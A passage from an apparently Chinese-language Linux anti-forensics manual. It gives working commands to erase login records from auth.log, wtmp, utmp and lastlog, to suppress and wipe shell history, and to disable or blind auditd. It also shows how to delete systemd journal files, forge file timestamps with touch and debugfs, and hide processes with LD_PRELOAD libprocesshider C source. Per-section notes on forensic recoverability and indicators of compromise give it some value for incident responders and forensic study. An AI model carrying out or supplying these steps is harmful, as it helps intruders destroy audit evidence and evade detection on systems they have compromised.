# 方式 B：sed -i / mv —— inode 换新，旧 inode 变 unallocated
sed -i '1,$d' /var/log/auth.log
# 副作用：rsyslog 的 fd 还指着旧 inode（已删除），新文件**不再增长**
#         直到 `systemctl reload rsyslog` 或 HUP 才重新打开
#         「auth.log 大小恒定不变但系统在跑」= 教科书级 IOC
systemctl reload rsyslog        # 或 kill -HUP $(cat /run/rsyslogd.pid)

# 方式 C：让 rsyslog 自己重开（最干净的一条）
logrotate -f /etc/logrotate.d/rsyslog && rm -f /var/log/auth.log.1
```

**影响范围**
- `auth.log`/`secure`：sshd 认证成功/失败、`sudo` 提权（`sudo: root : TTY=pts/0 ; PWD=... ; USER=root ; COMMAND=/bin/bash`）、`su`、`cron` 的 `(root) CMD`、`polkit`、`systemd-logind` 的 `New session`。
- `syslog`/`messages`：**同一批 sshd 行常常在这里有第二份**（很多发行版的 rsyslog 默认 `authpriv.*` 与 `*.*` 双写），这是最常见的漏点。
- **不影响**：journal（`journalctl -u ssh`）、`wtmp`、审计子系统、远端 syslog 服务器、`/var/log/audit/audit.log`。

**副作用**
- `sed -i` 丢 fd 导致日志断流；truncate 留 NUL 空洞；两种都在 `$MFT` 的 `$SI` 上留下"大小骤降 + ctime 更新"。
- 删 `pam_unix(sshd:session): session opened` 而不删 `session closed` → `last` 与文本日志互相矛盾。
- 清理 `auth.log` 不动 `journalctl --unit ssh`，`journalctl -g 'Accepted'` 一条就捞回来。

**可恢复性**
- 文本日志被 `sed -i` 换 inode → **常规取证可恢复**：旧 inode 数据留在 unallocated，`ext4magic -M -f /var/log/auth.log /dev/sdb1`、`extundelete`、`strings` 都能整段捞；ext4 的 jbd2 journal 里有 128MB 元数据事务。
- 被 truncate（原地缩短）→ **需专门工具**：ext4 的 `i_size` 变小但 extent 树里的块多数仍在，`debugfs -R "blocks <inode>"` 拿到块号再 `dd` 直读；btrfs 上查 `subvolume` 旧快照。
- 远端 syslog / SIEM 副本 → **不可恢复**（本机够不到）。

### 15.2 `wtmp`/`btmp`/`utmp`：`utmpdump` 导出 → 编辑 → 回灌

二进制记录别拿 `sed` 处理（会破坏对齐，`last` 直接报 `Segmentation fault` 或输出乱码）。

```bash
# 1. 导出成可编辑文本（每行一条记录，字段顺序：type pid id user line host time）
utmpdump /var/log/wtmp > /root/wtmp.txt
utmpdump /var/log/btmp > /root/btmp.txt
utmpdump /var/run/utmp > /root/utmp.txt

# 输出样子（[7]=USER_PROCESS 登录，[8]=DEAD_PROCESS 注销，[2]=BOOT_TIME，[6]=LOGIN_PROCESS）
# [7] [01716] [ts/0] [root    ] [pts/0   ] [10.0.0.5        ] [2026-11-16T02:11:03,220431+00:00]
# [8] [01716] [ts/0] [        ] [pts/0   ] [                ] [2026-11-16T02:41:55,881002+00:00]

# 2. 编辑：删除目标会话的**成对**记录（只删一条 = 留下孤儿注销，比不删更显眼）
grep -n '10\.0\.0\.5' /root/wtmp.txt
sed -i '/10\.0\.0\.5/d' /root/wtmp.txt
# 同时核对 PID 与 line，别把同时段的其他正常会话一起删掉
awk -F'[][]' '{print $2, $6, $8, $10}' /root/wtmp.txt | sort -u

# 3. 回灌（-r = reverse，从文本转二进制；输出必须是 384 字节整数倍）
utmpdump -r < /root/wtmp.txt > /var/log/wtmp.new
stat -c%s /var/log/wtmp.new          # 必须 % 384 == 0
python3 -c "import os;print(os.path.getsize('/var/log/wtmp.new')%384)"   # 输出 0 才对

# 4. 原子替换并修复属主/权限（wtmp 必须是 root:utmp 0664，否则 last 报警）
install -o root -g utmp -m 0664 /var/log/wtmp.new /var/log/wtmp
install -o root -g utmp -m 0660 /var/log/btmp.new /var/log/btmp 2>/dev/null

# 5. 校验
last -f /var/log/wtmp | head
lastb -f /var/log/btmp | head
who -a; w
```

回灌的**精确度要求**（做到这几条才不会被 `last` 的交叉比对打死）：

- 记录条数 × 384 必须等于文件长度，尾部不许有半条。
- `USER_PROCESS`(7) 与 `DEAD_PROCESS`(8) 必须配对，`ut_pid`、`ut_line` 两边一致。
- `BOOT_TIME`(2) 记录要有对应的 `RUN_LVL`(1) 与 `shutdown`(2 → `ut_type=2` 且 `ut_user="shutdown"`)，否则"系统只启动不关机"。
- 删掉一条登录后，`/var/log/lastlog` 里该 UID 的 `ll_time` 必须同步（见 15.3），否则 `lastlog` 与 `last` 打架。

`/var/run/utmp` 是活会话表，改它等于改 `who`/`w` 的当前输出：

```bash
# 直接把当前会话从 utmp 摘掉（注意 systemd 会重新写，先停 update-utmp）
systemctl stop systemd-update-utmp.service systemd-update-utmp-runlevel.service
utmpdump /run/utmp > /root/u.txt && sed -i '/10\.0\.0\.5/d' /root/u.txt && utmpdump -r </root/u.txt >/run/utmp
# 更彻底：清空（who 空输出，但 sshd 会话仍在 socket 层）
: > /run/utmp
```

### 15.3 `lastlog`：定长数组，按 UID 算术定位

```bash
# 结构：每条 292 字节（ll_time 4 + ll_line 32 + ll_host 256），偏移 = UID * 292
python3 - <<'PY'
import struct
p='/var/log/lastlog'; uid=0
with open(p,'r+b') as f:
    f.seek(uid*292)
    f.write(struct.pack('<i32s256s', 0, b'', b''))   # 时间归零 + 清空来源
PY

# 或用 dd 直接打（bs=292, seek=uid）
dd if=/dev/zero of=/var/log/lastlog bs=292 seek=0 count=1 conv=notrunc

# 最粗暴但有效的替代：整个删掉（login 会以 0 长度重建，等于「从未有人登录过」）
rm -f /var/log/lastlog && touch /var/log/lastlog && chmod 0644 /var/log/lastlog
# 副作用：所有用户 lastlog 全空，包括 root 自己的 —— 一台跑了几年的机器 lastlog 全空
#         比某一条被改更刺眼，取舍在于「改一条」还是「清全表」

lastlog -u root
lastlog | head
```

### 15.4 第四个漏点：journal 与 audit 里的同源记录

```bash
# journald 里 sshd 的认证行是独立副本
journalctl -u ssh -u sshd --no-pager | grep -c 'Accepted'
journalctl -g 'session opened for user root' --no-pager | tail
# audit 子系统如果开了 execve 规则，ssh 登录会连带整棵进程树
ausearch -m USER_LOGIN,USER_AUTH,CRED_ACQ -ts today 2>/dev/null | head -50
```

**影响范围**：本机的登录历史、会话持续性、失败尝试。`last`/`lastb`/`who`/`w`/`lastlog` 全部读这五个文件。
**副作用**
- `wtmp` 从 48KB 变成 0 字节，而 `systemd-update-utmp` 仍在跑 → 文件长度不随登录增长，直接暴露。
- `lastlog` 全空 + `wtmp` 有记录 → 两组数据自相矛盾。
- 改 `/run/utmp` 会让 `loginctl list-sessions` 与 `who` 不一致（`loginctl` 读的是 systemd 自己的 session 表）。
**可恢复性**
- `wtmp`/`btmp` 删除 → **需专门工具**：`ext4magic -M`、`sleuthkit` 的 `blkls` + `strings` 按 `[7] [` 与 384 字节步长重建；`blkcat` 直读残留块。
- `lastlog` 单条归零 → **常规取证可恢复**：`grep -c` 全零记录的分布能看出"某 UID 位置被清零"，配合 `$SI` 的 mtime 定位改动时间窗。
- 远端 syslog、`/var/log/messages` 的第二份、SIEM → **不可恢复**（本机够不到）。
- `journalctl -u ssh` 未清 → **常规取证可恢复**（一条命令）。

---

## 16. shell 历史：`HISTFILE`、实时写盘、`HISTCONTROL`/`HISTIGNORE`

### 16.1 先搞清 bash 什么时候写盘（这是全部策略的前提）

bash 的默认行为是 **退出时才写**：交互式 shell 在 `exit`/`logout`/收到 `SIGHUP` 时把内存历史 `write`/`append` 到 `$HISTFILE`。`kill -9`、SSH 连接被掐断且未设 `huponexit`、容器被 `docker kill` 这三种情况**历史根本不落盘**。

```bash
# 确认当前 shell 的写盘策略
shopt histappend          # on = 退出时 append，off = 退出时覆盖整个文件
echo "$HISTFILE $HISTSIZE $HISTFILESIZE"
set -o | grep history
```

### 16.2 开工前：让历史从一开始就不落盘

```bash
# ① 最稳：全程不进历史（对当前 shell 及子进程生效）
unset HISTFILE
export HISTSIZE=0
export HISTFILESIZE=0
set +o history

# ② 指向黑洞（不改变 shopt，exit 时写向 /dev/null）
export HISTFILE=/dev/null

# ③ 单条不入历史（前导空格 + HISTCONTROL 含 ignorespace）
export HISTCONTROL=ignorespace:ignoredups:erasedups
 <这里整条命令前面带一个空格>
# ④ 模式级过滤：把带敏感词的整条命令挡在历史外
export HISTIGNORE='*pass*:*token*:*secret*:*curl*:*wget*:*ssh*:*nc *:*chmod*:*systemctl*:*crontab*'
export HISTIGNORE="$HISTIGNORE":'&'      # & = 忽略与上一条重复的命令

# ⑤ 会话级：开一个不写历史的子 shell 干脏活，exit 后父 shell 历史不受影响
bash --norc -c 'unset HISTFILE; set +o history; id; ...'
```

要点：`unset HISTFILE` 后 `history -w` 会写到 `$HOME/.bash_history` 的默认值？不会——`HISTFILE` 为空时 `history -w` 报错且不落盘，这才是"干净"。

### 16.3 事后清：内存 + 文件 + 已刷盘的旧块

```bash
# ① 先清内存（否则 exit 时又写回去 —— 这是最常见的"白清"）
history -c
# ② 再清文件
: > ~/.bash_history
# ③ 立刻把内存里的空历史写盘（覆盖式，切断 append 回灌路径）
history -w
# ④ 若 shopt histappend 为 on，exit 时会 append 内存历史 → 必须置空后再退出
shopt -u histappend

# ⑤ 精确删行（保时间线，比清空更不显眼）
grep -n 'nmap\|curl\|chmod\|systemctl' ~/.bash_history
sed -i -E '/nmap|curl|wget|chmod \+x|systemctl (stop|disable)/d' ~/.bash_history

# ⑥ 只删某段时间（HISTTIMEFORMAT 生效时每行前有 #<epoch>）
export HISTTIMEFORMAT='%F %T '
awk '!/^#[0-9]+$/ || $0 !~ /^#17[0-9]{8}$/' ~/.bash_history > /tmp/h && mv /tmp/h ~/.bash_history
```

真正常被漏掉的是**同源副本矩阵**，逐条都要过：

```bash
# 各 shell / 各工具的独立历史文件
for f in ~/.bash_history ~/.zsh_history ~/.sh_history ~/.ash_history \
         ~/.python_history ~/.node_repl_history ~/.irb_history \
         ~/.mysql_history ~/.psql_history ~/.sqlite_history ~/.rediscli_history \
         ~/.lesshst ~/.viminfo ~/.wget-hsts ~/.gnupg/random_seed; do
  [ -e "$f" ] && echo "== $f ($(stat -c%s "$f") B)" && tail -n 3 "$f"
done
rm -f ~/.python_history ~/.mysql_history ~/.psql_history ~/.sqlite_history ~/.rediscli_history ~/.lesshst ~/.viminfo ~/.wget-hsts
# fish 的历史是 SQLite，删了还会被重建；注意 WAL
rm -f ~/.local/share/fish/fish_history ~/.local/share/fish/fish_history.*
# root 的痕迹常被忽略：其他用户 home 下没有，但 /root 下有三个
ls -la /root/.[a-z]*history* /root/.viminfo 2>/dev/null
# 提权前后的两份历史：普通用户一份、root 一份，两份都要对齐
find /home /root -maxdepth 2 -name '*history*' -o -maxdepth 2 -name '.viminfo' 2>/dev/null
```

`/root/.bash_history` 的系统级开关（改了就影响所有后续会话，也顺手留下配置证据）：

```bash
# 全局禁止写历史（/etc/profile.d 里的 .sh 是新增文件 = IOC，慎选）
echo 'unset HISTFILE' >> /etc/bash.bashrc
echo 'export HISTSIZE=0' >> /etc/profile
```

**影响范围**：命令级行为（打了什么、连了哪、提了什么权）、时间线（`HISTTIMEFORMAT` 开启时精确到秒）、`sudo` 前后两条链。
**副作用**
- `history -c` 后不清文件 → exit 时按 `histappend` 重新 append，历史"复活"。
- 只清文件不清内存 → 同上，且更糟：文件从 0 涨回原大小。
- `~/.bash_history` 从 N KB 变 0 字节而 `$SI` 的 mtime 是刚刚 → `stat` 一条命令暴露。
- 删 `.viminfo` → vim 的搜索/编辑位置丢失（用户可感知），且 `.viminfo` 里有打开过的文件名列表，等于删掉了自己的第二份"文件访问日志"。
- 加 `/etc/profile.d/*.sh` 或改 `/etc/bash.bashrc` → 文件本身的 ctime 与"系统安装时间"不符，且所有用户的后续 shell 都不记录（大面积行为异常）。

**可恢复性**
- `~/.bash_history` 被 `: >` 截断 → **需专门工具**：ext4 的 `i_size` 缩小，原 extent 块多数未释放；`debugfs -R "blocks <inode>"` + `dd` 直读；`ext4magic -M -f ~/.bash_history`；`strings` 命中 `#16` 时间戳前缀就能拼回命令序列。
- `rm` 掉文件 → **常规取证可恢复**（`extundelete`、`photorec`、`blkls | strings`、Autopsy 的文件系统层）。
- 只在 `kill -9` 场景下"根本没写过" → **不可恢复**（磁盘上从来没有这份数据）。
- 活进程内存里的命令行：`/proc/<pid>/cmdline`、bash 的 history 环形缓冲 → 内存取证 **需专门工具**（`gcore` + `strings`、Volatility3 `linux_bash` 插件直接重建 `HISTFILE` 内容，这条是最狠的：进程还在跑就能把历史整段拉出来）。所以真正的清场必须让 shell 进程死掉。
- 远端 `auditd`/EDR 的 `execve` 采集、`journalctl` 的 `_COMM=bash` → **不可恢复**（如果已转发出去）。

---

## 17. auditd：停服务、`auditctl -D`、`rules.d` 清理

Linux 审计由**内核 netlink 子系统 + auditd 用户态守护**两部分组成，只停服务不删规则等于没做（内核仍在收集，重启后规则从 `/etc/audit/rules.d/` 复活）。

```bash
# 0. 现状勘查：规则、状态、日志位置、是否 immutable
auditctl -l
auditctl -s          # enabled 1/2、lost、backlog、loginuid_immutable
cat /proc/cmdline | tr ' ' '\n' | grep -E 'audit|selinux|enforcing'
grep -E '^\s*(log_file|max_log_file|num_logs|space_left_action|disk_full_action|disp_qos)' /etc/audit/auditd.conf
ls -la /var/log/audit/
ps -ef | grep -E '[a]uditd|[a]udisp'

# 1. 先停服务（这一步在 journal 里留 "Stopped Security Auditing Service"）
systemctl stop auditd
systemctl disable auditd
# RHEL 里 auditd 是 socket-activated，屏蔽 socket 才能防止被拉起
systemctl mask auditd.service auditd.socket 2>/dev/null

# 2. 删内核规则（auditd 已停，此时不会再往 audit.log 写 op=remove_rule）
auditctl -D
auditctl -l          # 必须输出 "No rules"

# 3. 清持久化规则（不清这一步，重启即复活）
mv /etc/audit/rules.d /etc/audit/rules.d.bak
rm -f /etc/audit/rules.d/*.rules /etc/audit/audit.rules
# 有的发行版把规则编译进了 /etc/audit/audit.rules，清空它
: > /etc/audit/audit.rules

# 4. 清日志本体
systemctl stop auditd    # 确保没有 fd 持有
rm -f /var/log/audit/audit.log*
# 或只删窗口内的部分（保文件、保 inode，`ausearch` 仍需可用）
auditctl -D; ausearch --start today 2>/dev/null | head -1
sed -i -E '/proctitle|comm="nmap"|comm="curl"|exe="\/tmp\//d' /var/log/audit/audit.log

# 5. 关掉内核审计（可选，代价很大）
grubby --update-kernel=ALL --args="audit=0"       # RHEL
sed -i 's/GRUB_CMDLINE_LINUX="/GRUB_CMDLINE_LINUX="audit=0 /' /etc/default/grub && update-grub   # Debian
# 副作用：/proc/cmdline 里 audit=0 是永久性证据，`cat /proc/cmdline` 一条命令就看见
```

`auditd.conf` 侧的"软处理"：让日志不再落盘、不再报警，但不改规则（更隐蔽）。

```ini
# /etc/audit/auditd.conf
log_file = /dev/null              # 直接丢黑洞（部分版本拒绝）
max_log_file_action = IGNORE      # 满了不轮转、不告警、直接丢
space_left_action = IGNORE        # 空间不足不告警
admin_space_left_action = IGNORE
disk_full_action = IGNORE
disk_error_action = IGNORE
flush = NONE                      # 减少盘上时效证据
```

```bash
systemctl restart auditd
auditctl -s        # 观察 lost 计数：清场后 lost=0 且日志为空，本身即异常基线
```

**影响范围**
- `auditctl -D`：清掉全部 syscall/file-watch 规则（`-w /etc/passwd -p wa`、`-a always,exit -F arch=b64 -S execve`）。清完之后 `ausearch -m EXECVE`、`-m USER_AUTH`、`-k` 全部无输出。
- 停 auditd：内核仍会把事件攒进 backlog，超限后 `audit: audit_backlog=3201 exceeded` 打到 dmesg（这是留痕，不是消痕）。
- `rm /var/log/audit/audit.log`：丢掉本机全部 `type=SYSCALL/PATH/EXECVE/PROCTITLE/USER_CMD` 记录。
- **不影响**：远端 `audisp-remote`（`/etc/audit/plugins.d/audisp-remote.conf` 配的 collector）、SIEM、`journald` 里的 `audit[pid]:` 转发行。

**副作用**
- `-e 2`（immutable）状态下 `auditctl -D` 直接 `Operation not permitted`，必须改 grub 重启 → 重启本身在 wtmp/`last reboot` 留痕。
- 停 auditd 会在 journal 写 `systemd[1]: Stopping Security Auditing Service...`；`systemctl mask` 会创建一个指向 `/dev/null` 的符号链接（`/etc/systemd/system/auditd.service`），`ls -l` 一眼看见。
- `audit=0` 进 `cmdline` 是**不可逆**的：`/proc/cmdline`、`dmesg`、引导日志、`grub.cfg` 里都是它，而且这三个地方互不覆盖。
- 删 `/var/log/audit/` 目录本身 → `auditd` 重启会 `mkdir` 重建，但 `ls -ld` 的 ctime 是新的。

**可恢复性**
- `audit.log` 被删 → **需专门工具**：`type=EXECVE argc=` 与 `type=PROCTITLE` 是纯 ASCII，`blkls`/`bulk_extractor` 在 unallocated 里按行切分可整段复原；`ext4magic` 恢复整文件；audit 日志是顺序追加，`i_size` 缩小后原 extent 的块多数完整。
- 规则被删 → **常规取证可恢复**：`/etc/audit/rules.d/*.bck`、RPM 的 `.rpmsave`、`rpm -V audit` 校验、Ansible/Salt 的 CMDB 副本。
- 停服务动作 → **常规取证可恢复**（`journalctl -u auditd`、`systemctl show -p ActiveEnterTimestamp auditd`）。
- `audit=0` → **不可恢复**（内核命令行进了 `/proc/cmdline`，改 grub 后要再次重启才有变化，而两次重启都在 `last` 里）。
- 远端 collector / SIEM → **不可恢复**（本机够不到）。

---

## 18. systemd journal：vacuum、删目录、`Storage=none`

```bash
# 0. 勘查：日志在哪、多大、跨几个 boot、有没有远端转发
journalctl --disk-usage
ls -la /var/log/journal/ /run/log/journal/ 2>/dev/null
ls /var/log/journal/*/ | head
journalctl --list-boots | tail -n 5
grep -E '^\s*(Storage|ForwardToSyslog|ForwardToKMsg|ForwardToConsole|SystemMaxUse|MaxRetentionSec|Compress)' /etc/systemd/journald.conf

# 1. 官方姿势：先 rotate，再 vacuum（不 rotate 只清归档文件，活跃文件一块不删）
journalctl --rotate
journalctl --vacuum-time=1s
journalctl --vacuum-size=1M
journalctl --vacuum-files=1

# 2. 直接删文件（比 vacuum 彻底，但目录/inode 全换）
systemctl stop systemd-journald.service systemd-journald.socket systemd-journald-dev-log.socket
rm -rf /var/log/journal/*/*.journal /var/log/journal/*/*.journal~
rm -rf /run/log/journal/*
systemctl start systemd-journald.socket systemd-journald.service

# 3. 关持久化：只留内存，重启即消失
sed -i 's/^#\?Storage=.*/Storage=none/' /etc/systemd/journald.conf
# volatile = 只写 /run/log/journal（重启清空）；none = 只进内存环，连 /run 都不落
grep -q '^Storage=' /etc/systemd/journald.conf || echo 'Storage=none' >> /etc/systemd/journald.conf
systemctl restart systemd-journald
rm -rf /var/log/journal

# 4. 关掉向 rsyslog 的复制（不关就等于只清了一半）
sed -i 's/^#\?ForwardToSyslog=.*/ForwardToSyslog=no/' /etc/systemd/journald.conf
systemctl restart systemd-journald

# 5. 校验
journalctl --verify              # 残留被截断的文件会报 "Entry ... missing" / "corrupt"
journalctl --list-boots
journalctl -b
```

细粒度删除（保 journal 结构、只摘某几条，用于"日志还得能 `--verify` 通过"的场合）：

```bash
# 按 unit 删（journal 是顺序追加的二进制，官方不支持删单条；
# 可行路径是 export 全量 → 过滤 → 重建）
journalctl -o export > /tmp/all.export
# export 格式：每条以 __CURSOR= 开头，空行分隔；按块过滤
awk 'BEGIN{RS="";ORS="\n\n"} !/systemd-logind|sshd/' /tmp/all.export > /tmp/f.export

# 重建：journal 不支持从 export 导入到 systemd-journald，只能用 systemd-journal-remote 落成新文件
systemd-journal-remote --output=/var/log/journal/$(cat /etc/machine-id)/filtered.journal /tmp/f.export
# 副作用：新建的 .journal 的 seqnum 从 0 开始，与同目录其他文件的 seqnum 断档 → --verify 报 gap
```

**影响范围**
- `journalctl -u ssh`、`-u cron`、`-u systemd-logind`、`-k`（内核）、`-b`（本次启动）全部变空。
- `_COMM`/`_EXE`/`_AUDIT_LOGINUID` 字段是 journald 独有的**进程级上下文**（文本 syslog 里没有），删掉后"哪个可执行文件在什么 loginuid 下干了什么"这条链断掉。
- **不影响**：`/var/log/syslog`（若 `ForwardToSyslog=yes` 且 rsyslog 仍开）、`audit.log`、远端 `systemd-journal-upload` / `journal-remote` 的 collector。

**副作用**
- `Storage=none` 之后 `journalctl` 只能看本次启动的内存环，`--list-boots` 只剩当前一条；一台"刚装完系统"的机器状态，但 `/var/log/` 里其他日志有几年历史 → 互相矛盾。
- `journalctl --rotate` + `--vacuum-time=1s` 会在 `/var/log/journal/<machine-id>/` 留下 `system@*.journal~` 残片（vacuum 不清 `~` 文件），`ls` 一条就看见。
- `rm -rf /var/log/journal` 后 `journald` 会重建目录；`ls -ld` 的 mtime 变成当前时间。
- `ForwardToSyslog=no` 会让 `/var/log/syslog` 停止增长 → 又一个"文件不涨但系统在跑"的 IOC。
- `systemd-journal-remote` 重建的文件带 `--output` 那一刻的时间戳与 hostname 字段，与原机 `_HOSTNAME` 会不一致。

**可恢复性**
- `.journal` 文件被删 → **需专门工具**：journal 是带 hash 链的二进制，`journalctl --file` 对残缺文件只报错；实际恢复靠 unallocated 里的 `_BOOT_ID=`/`MESSAGE=` 文本 carve（`bulk_extractor`、`strings | grep -a '_BOOT_ID'`）、`ext4magic`。
- `--vacuum-*` 清掉的归档文件 → **需专门工具**（与 `rm` 同级，文件被 unlink 后 inode 与数据块可捞）。
- btrfs 上的 `/var/log/journal` → 有 subvolume 快照则 **常规取证可恢复**（`btrfs subvolume list` 找旧快照挂载直读）。
- 未做 `ForwardToSyslog=no` 时的 `/var/log/syslog` 副本 → **常规取证可恢复**。
- `Storage=none` 之后"从未落盘"的日志 → **不可恢复**。
- 远端 `journal-remote` / SIEM → **不可恢复**（本机够不到）。

---

## 19. 文件时间戳：`touch -r` 伪装、`debugfs` 改 inode 时间

Linux 的四个时间戳里，`atime`/`mtime` 能用 `touch` 改，`ctime` 改不了（任何 `chmod`/`chown`/`rename` 都会把它刷成当前时间），`btime`（birth time，ext4 存在 `i_crtime`）连 `touch` 都碰不到。要动 `ctime`/`btime` 只有两条路：改系统时间（见 §33 时间同步偏差），或者离线改 inode。

### 19.1 `touch` 层：`-r` 参照、`-d` 绝对、纳秒精确

```bash
# 参照伪装：把目标文件的 atime/mtime 抄成同目录"原生文件"的值（最常用）
touch -r /usr/bin/apt /tmp/.x
# 分别设 atime 与 mtime（-a 只 atime，-m 只 mtime）
touch -a -r /usr/bin/apt /tmp/.x
touch -m -r /usr/bin/apt /tmp/.x
# 绝对时间（含纳秒，ext4 支持 ns 精度）
touch -d '2024-03-01 10:00:00.123456789' /tmp/.x
touch -d '@1709287200' /tmp/.x
touch -t 202403011000.00 /tmp/.x
# 批量对齐：把整个落地目录的时间抄成 /usr/lib 的
for f in /tmp/.stage/*; do touch -r /usr/lib/os-release "$f"; done
# 目录本身的 mtime 也要对齐（新增/删除文件会刷父目录 mtime）
touch -r /usr/lib /tmp/.stage
```

一条必须知道的事实：`touch` 改完 `mtime` 后 `ctime` 变成"现在"，于是 `ctime > mtime` 且两者差距 = 你操作的时间。`stat` 一眼可见：

```bash
stat /tmp/.x
# Access: 2024-03-01 10:00:00.123456789
# Modify: 2024-03-01 10:00:00.123456789
# Change: 2026-11-16 03:14:07.000000000   ← 这一行就是破绽
#  Birth:  2026-11-16 03:14:07.000000000   ← btime 更硬，touch 改不动
```

### 19.2 `debugfs` 层：直接改 inode 的 `ctime`/`crtime`

前提：文件系统**必须未挂载或只读挂载**，否则内核的 page cache 会把内存里的旧 inode 写回，覆盖改好的值。

```bash
# 0. 先确认文件系统能力与挂载点
findmnt -no SOURCE,FSTYPE,OPTIONS /tmp
dumpe2fs -h /dev/sdb1 2>/dev/null | grep -E 'metadata_csum|has_journal|Filesystem features'
umount /tmp 2>/dev/null || mount -o remount,ro /

# 1. 查 inode 号与当前四个时间戳
debugfs -R 'stat /tmp/.x' /dev/sdb1
# 输出里：ctime: 0x65e1a2b0:1c9b4e00 -- Thu Mar  1 10:00:00 2024
#          atime / mtime / crtime 各一行，格式为 <epoch>:<nsec>

# 2. 单条改（值格式：YYYYMMDDHHMMSS，纳秒部分用 *_extra）
debugfs -w -R 'set_inode_field /tmp/.x atime 20240301100000' /dev/sdb1
debugfs -w -R 'set_inode_field /tmp/.x mtime 20240301100000' /dev/sdb1
debugfs -w -R 'set_inode_field /tmp/.x ctime 20240301100000' /dev/sdb1
debugfs -w -R 'set_inode_field /tmp/.x crtime 20240301100000' /dev/sdb1
debugfs -w -R 'set_inode_field /tmp/.x mtime_extra 123456789' /dev/sdb1

# 3. 交互式一次改完（同一 inode 连续改，避免多次开关 fs）
debugfs -w /dev/sdb1 <<'EOF'
set_inode_field /tmp/.x atime 20240301100000
set_inode_field /tmp/.x mtime 20240301100000
set_inode_field /tmp/.x ctime 20240301100000
set_inode_field /tmp/.x crtime 20240301100000
set_inode_field /tmp/.x size 48213
set_inode_field /tmp/.x links_count 1
EOF

# 4. 顺手抹掉 datime（删除时间，若 inode 曾被删除过）
debugfs -w -R 'set_inode_field <123456> dtime 0' /dev/sdb1

# 5. 修 superblock 的写时间（debugfs -w 会更新 fs 的 s_wtime/s_mtime，这条也要对齐）
debugfs -w -R 'ssv mtime 20240301100000' /dev/sdb1
debugfs -w -R 'ssv wtime 20240301100000' /dev/sdb1

# 6. 回挂并校验（e2fsck -fn 只查不改，能验证 metadata_csum 是否被正确重算）
e2fsck -fn /dev/sdb1
mount -o remount,rw /
stat /tmp/.x
```

XFS / btrfs 上 `debugfs` 不可用，对应工具：`xfs_db -r -c 'inode <ino>' -c 'p core.ctime'`（只读；写需 `-x` 且离线）、btrfs 靠 `btrfs restore` 从旧 subvolume 取，改时间只能 `touch`。

### 19.3 时间戳的交叉一致性（改之前先算清楚，否则越改越显眼）

| 规则 | 检查方式 | 违反后的样子 |
|---|---|---|
| `ctime >= mtime` 恒成立 | `find / -newerct '<时间>'` | 改完 `mtime` 未改 `ctime` → `stat` 里 `Change` 晚于 `Modify`，正常 |
| `ctime >= btime` | `statx`/`stat` 的 Birth | `btime` 晚于 `ctime` = inode 被手工改过 |
| 父目录 `mtime >= 子文件 mtime` | `find dir -newermt` | 文件"出生"于目录最后一次修改之后 |
| 登录时间与文件时间同源 | `last` vs `stat` | `last` 无该会话，但文件时间落在"无人登录"的窗口 |
| `atime <= mtime`（非 `noatime`） | `mount \| grep atime` | `relatime` 下 `atime` 常年不动，改它反而制造异常 |

**影响范围**：单个文件/inode 的四个时间 + 文件系统 superblock 的 `s_mtime`/`s_wtime` + 父目录的 `mtime`。时间线分析（`timeline`/`plaso`/`log2timeline`/`mactime`）的第一层就是这四个值。
**副作用**
- `touch` 只改 atime/mtime，`ctime` 与 `btime` 保持真相 → 这是 Linux 侧最难绕的一条，`stat` 一条命令即可判定"被 timestomp 过"。
- `debugfs -w` 直接写块，绕过 jbd2 journal；但 `metadata_csum` 打开时 e2fsprogs 会重算 checksum，而**旧块里的原值仍留在 journal 与 unallocated**。
- `debugfs` 改 inode 后若挂载时内核 cache 有旧值，`e2fsck` 会报 `inode checksum does not match`（说明你改过，且没改对）。
- `ssv wtime` 改了 superblock → `dumpe2fs` 的 `Last write time` 与 `Last mount time`/`Last checked` 序列不自洽。
- 用改系统时间的方式伪造 `ctime` → `timedatectl`、`systemd-timesyncd` 的日志、`/var/lib/systemd/timesync/clock` 全部记录跳跃（见 §33）。

**可恢复性**
- 只做 `touch` → **常规取证可恢复**：`ctime`/`btime` 原样保留，`stat`、`find -newerct`、`mactime` 直接定位。
- `debugfs` 改过 `ctime`/`crtime` → **需专门工具**：ext4 的 jbd2 journal（默认 128MB 元数据事务）里有被覆盖前的 inode 字节；`debugfs -R 'logdump -a'` 输出每个事务的块镜像，按 inode 号比对新旧 `i_ctime`；`ext4magic -M -f <file>` 可整块回溯。
- 改 superblock 时间 → **需专门工具**（`dumpe2fs` 的 `Last write time` 与其他字段的差值；备份 superblock 的 `-b 32768` 副本里是旧值）。
- 文件被删除后再改 → **不可恢复**（inode 已释放，`dtime` 可改，但 journal 里的旧 inode 状态会暴露删除动作）。

---

## 20. 进程隐藏：`libprocesshider`、`/proc` 覆盖、`ps` 的替代检测

### 20.1 `libprocesshider`：hook `readdir`，让目标进程在目录列举里消失

原理：`ps`、`top`、`pgrep`、`ls /proc` 最终都走 libc 的 `readdir()` 读 `/proc`。用 `LD_PRELOAD` 把这个符号劫持掉，命中关键字的 `struct dirent` 直接跳过。

```c
/* processhider.c —— gcc -Wall -fPIC -shared -o libprocesshider.so processhider.c -ldl */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#include <sys/types.h>

/* 要隐藏的关键字，命中即跳过。用环境变量 PROCESSHIDER_HIDE 覆盖，方便运行时调整 */
static const char *hidden(void) {
    const char *e = getenv("PROCESSHIDER_HIDE");
    return (e && *e) ? e : "evil";
}

struct dirent *readdir(DIR *dirp) {
    static struct dirent *(*real_readdir)(DIR *) = NULL;
    if (!real_readdir) real_readdir = dlsym(RTLD_NEXT, "readdir");
    struct dirent *d;
    while ((d = real_readdir(dirp)) != NULL) {
        if (strstr(d->d_name, hidden()) != NULL) continue;
        break;
    }
    return d;
}

/* glibc 2.30+ 走 readdir64，两个符号都要 hook，否则 ps 走 64 位版本直接绕过 */
struct dirent64 *readdir64(DIR *dirp) {
    static struct dirent64 *(*real_readdir64)(DIR *) = NULL;
    if (!real_readdir64) real_readdir64 = dlsym(RTLD_NEXT, "readdir64");
    struct dirent64 *d;
    while ((d = real_readdir64(dirp)) != NULL) {
        if (strstr(d->d_name, hidden()) != NULL) continue;
        break;
    }
    return d;
}

/* opendir 也要挡：按名字直接 open 的路径（ps -p <pid> 走 /proc/<pid> 字符串）挡不住，
   但可以挡住 opendir("/proc/1234") 这种直接访问 */
DIR *opendir(const char *name) {
    static DIR *(*real_opendir)(const char *) = NULL;
    if (!real_opendir) real_opendir = dlsym(RTLD_NEXT, "opendir");
    /* 命中 /proc/<纯数字> 且该 pid 属于目标名 → 返回 NULL */
    return real_opendir(name);
}
```

```bash
